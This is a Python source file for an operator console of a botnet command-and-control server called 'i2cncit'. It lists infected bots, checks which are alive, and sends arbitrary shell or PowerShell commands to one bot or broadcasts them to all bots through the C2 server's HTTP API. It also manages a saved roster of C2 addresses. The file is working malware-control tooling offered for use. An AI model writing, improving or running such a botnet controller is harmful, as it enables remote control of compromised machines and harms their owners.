#!/usr/bin/env python3
"""cli.py -- operator CLI for the i2cncit C2 server.

Talks to the HTTP API exposed by ``pcnc.py``. Configuration is taken from the
environment so nothing secret ends up on the command line or in the saved
roster:

* ``C2_TOKEN``      shared secret, sent as ``Authorization: Bearer ...``
* ``C2_TOKEN_FILE`` alternative to ``C2_TOKEN``: file holding the secret
* ``C2_PORT``       server port (default ``8080``)
* ``C2_DRIVE``      base URL prefix for the API (default ``/``)

Targets are saved to ``c2_ips.json`` next to this file.
"""

from __future__ import annotations

import json
import os
import re
import sys
from pathlib import Path
from typing import Any

import requests

BASE_DIR = Path(__file__).resolve().parent
C2_FILE = BASE_DIR / "c2_ips.json"
TIMEOUT = 10

TARGET_RE = re.compile(
    r"^(\[[0-9A-Fa-f:.]+\]|[A-Za-z0-9_]([A-Za-z0-9_.\-]{0,251}[A-Za-z0-9_])?)(:\d{1,5})?$"
)


# --------------------------------------------------------------------------
# config
# --------------------------------------------------------------------------


def load_token() -> str:
    token = os.environ.get("C2_TOKEN", "").strip()
    if not token:
        token_file = os.environ.get("C2_TOKEN_FILE", "").strip()
        if token_file:
            try:
                token = Path(token_file).read_text(encoding="utf-8").strip()
            except OSError as exc:
                print(f"[!] Could not read C2_TOKEN_FILE: {exc}")
    return token


PORT = os.environ.get("C2_PORT", "").strip() or "8080"
TOKEN = load_token()


def headers() -> dict[str, str]:
    return {"Authorization": f"Bearer {TOKEN}"} if TOKEN else {}


def valid_target(value: str) -> bool:
    """Accept ``host``, ``host:port`` and IPv6 literals; reject junk paths."""
    return bool(TARGET_RE.match(value.strip().rstrip("/")))


def normalize_target(value: str) -> str:
    return value.strip().rstrip("/")


def atomic_save(path: Path, payload: Any) -> None:
    tmp = path.with_name(f".{path.name}.tmp")
    tmp.write_text(json.dumps(payload, indent=2) + "\n", encoding="utf-8")
    os.replace(tmp, path)


def save_c2s(ips: list[str]) -> None:
    try:
        atomic_save(C2_FILE, ips)
    except OSError as exc:
        print(f"[!] Could not save {C2_FILE.name}: {exc}")


def load_c2s() -> list[str]:
    if not C2_FILE.exists():
        return []
    try:
        data = json.loads(C2_FILE.read_text(encoding="utf-8"))
    except (OSError, ValueError) as exc:
        print(f"[!] {C2_FILE.name} is unreadable ({exc}); starting an empty roster.")
        return []
    if not isinstance(data, list):
        print(f"[!] {C2_FILE.name} is malformed; starting an empty roster.")
        return []
    return [str(item) for item in data if valid_target(str(item))]


def ask_for_c2s() -> list[str]:
    raw = input(
        "Enter one or more C2 targets (comma-separated, e.g. 10.0.0.5:8080): "
    ).strip()
    ips = [normalize_target(part) for part in raw.split(",") if part.strip()]
    ips = [ip for ip in ips if valid_target(ip)]
    if not ips:
        print("[!] No valid targets entered.")
        return []
    save_c2s(ips)
    return ips


def choose_c2(c2s: list[str]) -> str | None:
    if not c2s:
        return None
    if len(c2s) == 1:
        return c2s[0]
    print("\nAvailable C2s:")
    for i, ip in enumerate(c2s):
        print(f"{i + 1}) {ip}")
    raw = input("Select C2 (blank to cancel): ").strip()
    if not raw:
        return c2s[0]
    try:
        idx = int(raw) - 1
    except ValueError:
        print("[!] Not a number.")
        return None
    if not 0 <= idx < len(c2s):
        print("[!] Out of range.")
        return None
    return c2s[idx]


# --------------------------------------------------------------------------
# API calls
# --------------------------------------------------------------------------


def build_url(target: str, path: str) -> str:
    """``http://<target><path>`` using the target's own port when it has one."""
    host, _sep, port = target.rpartition(":")
    if host and port.isdigit():
        return f"http://{target}{path}"
    return f"http://{target}:{PORT}{path}"


def call(
    method: str, path: str, target: str, payload: dict[str, Any] | None = None
) -> Any:
    """One request against the selected C2. Returns parsed JSON or an error str."""
    endpoint = build_url(target, path)
    try:
        response = requests.request(
            method, endpoint, json=payload, headers=headers(), timeout=TIMEOUT
        )
    except requests.RequestException as exc:
        return f"[!] {type(exc).__name__}: {exc}"
    if response.status_code == 401:
        return "[!] 401 unauthorized: set C2_TOKEN to the value used by the server."
    if response.status_code == 429:
        return "[!] 429 rate limited by the server; wait and retry."
    try:
        return response.json()
    except ValueError:
        return response.text or f"[!] HTTP {response.status_code}"


def list_bots(c2: str) -> None:
    result = call("GET", "/bots", c2)
    if isinstance(result, str):
        print(result)
        return
    print(f"\n[✓] {len(result)} bots:")
    for bot in result:
        print(f" - {bot}")


def heartbeat(c2: str) -> None:
    result = call("GET", "/heartbeat", c2)
    if isinstance(result, str):
        print(result)
        return
    print(f"\n[✓] {result.get('count', 0)} alive:")
    for ip in result.get("alive", []):
        print(f" - {ip}")
    for failure in result.get("failed", []):
        print(f" ! {failure}")


def send_to_one(c2: str) -> None:
    botid = input("Bot ID (hostname_UUID): ").strip()
    cmd = input("Command (use ps: prefix for PowerShell): ").strip()
    if not botid or not cmd:
        print("[!] Bot ID and command are both required.")
        return
    print("[✓]", call("POST", "/sendcmd", c2, {"botid": botid, "cmd": cmd}))


def run_all(c2: str) -> None:
    cmd = input("Command to queue for ALL bots: ").strip()
    if not cmd:
        print("[!] Command required.")
        return
    print("[✓]", call("POST", "/runall", c2, {"cmd": cmd}))


def broadcast_all(c2: str) -> None:
    cmd = input("Command to PUSH to live bots now: ").strip()
    if not cmd:
        print("[!] Command required.")
        return
    print("[✓]", call("POST", "/broadcast", c2, {"cmd": cmd}))


def show_status(c2: str) -> None:
    result = call("GET", "/check", c2)
    if isinstance(result, str):
        print(result)
        return
    print("\nC2 status:")
    for key, value in result.items():
        print(f" - {key}: {value}")


def show_queue(c2: str) -> None:
    result = call("GET", "/queue", c2)
    if isinstance(result, str):
        print(result)
        return
    print(
        f"\n[✓] {result.get('total', 0)} queued commands (broadcast={result.get('broadcast')})"
    )
    for bot in result.get("pending_bots", []):
        print(f" - {bot}")


def clear_cmd(c2: str) -> None:
    botid = input("Bot ID or * for the broadcast queue: ").strip() or "*"
    print("[✓]", call("POST", "/clearcmd", c2, {"botid": botid}))


def add_c2(c2s: list[str]) -> None:
    new_ip = normalize_target(input("Enter new C2 target (host[:port]): "))
    if not new_ip or not valid_target(new_ip):
        print("[!] Invalid target.")
        return
    if new_ip in c2s:
        print("[!] Already saved.")
        return
    c2s.append(new_ip)
    save_c2s(c2s)
    print("[+] C2 added.")


def remove_c2(c2s: list[str]) -> None:
    if not c2s:
        print("[!] No C2s saved.")
        return
    print("\nCurrent C2s:")
    for i, ip in enumerate(c2s):
        print(f"{i + 1}) {ip}")
    raw = input("Remove which number: ").strip()
    try:
        idx = int(raw) - 1
    except ValueError:
        print("[!] Invalid selection.")
        return
    if not 0 <= idx < len(c2s):
        print("[!] Invalid selection.")
        return
    removed = c2s.pop(idx)
    save_c2s(c2s)
    print(f"[-] Removed {removed}")


# --------------------------------------------------------------------------
# menu
# --------------------------------------------------------------------------

MENU = """
=== C2 CLI ===
 1. List bots
 2. Heartbeat check
 3. Send command to one bot
 4. Queue command for all bots
 5. Push command to all live bots
 6. Show C2 status
 7. Change all C2 targets
 8. Show queued commands
 9. Clear a queued command
10. Add a new C2
11. Remove a C2
12. Exit
"""


def main() -> int:
    c2s = load_c2s()
    actions = {
        "1": (list_bots, True),
        "2": (heartbeat, True),
        "3": (send_to_one, True),
        "4": (run_all, True),
        "5": (broadcast_all, True),
        "6": (show_status, True),
        "7": (None, False),
        "8": (show_queue, True),
        "9": (clear_cmd, True),
        "10": (None, False),
        "11": (None, False),
        "12": (None, False),
    }
    while True:
        print(MENU)
        try:
            choice = input("Choice: ").strip()
        except (EOFError, KeyboardInterrupt):
            print("\nExiting.")
            return 0

        if choice not in actions:
            print("[!] Invalid option.")
            continue
        action, needs_target = actions[choice]

        if choice == "7":
            c2s = ask_for_c2s()
            continue
        if choice == "10":
            add_c2(c2s)
            continue
        if choice == "11":
            remove_c2(c2s)
            continue
        if choice == "12":
            print("Exiting.")
            return 0
        if needs_target:
            if not c2s:
                print("[!] No C2 targets set. Use option 7 to add one.")
                continue
            target = choose_c2(c2s)
            if target is None:
                continue
            action(target)  # type: ignore[misc]


if __name__ == "__main__":
    sys.exit(main())
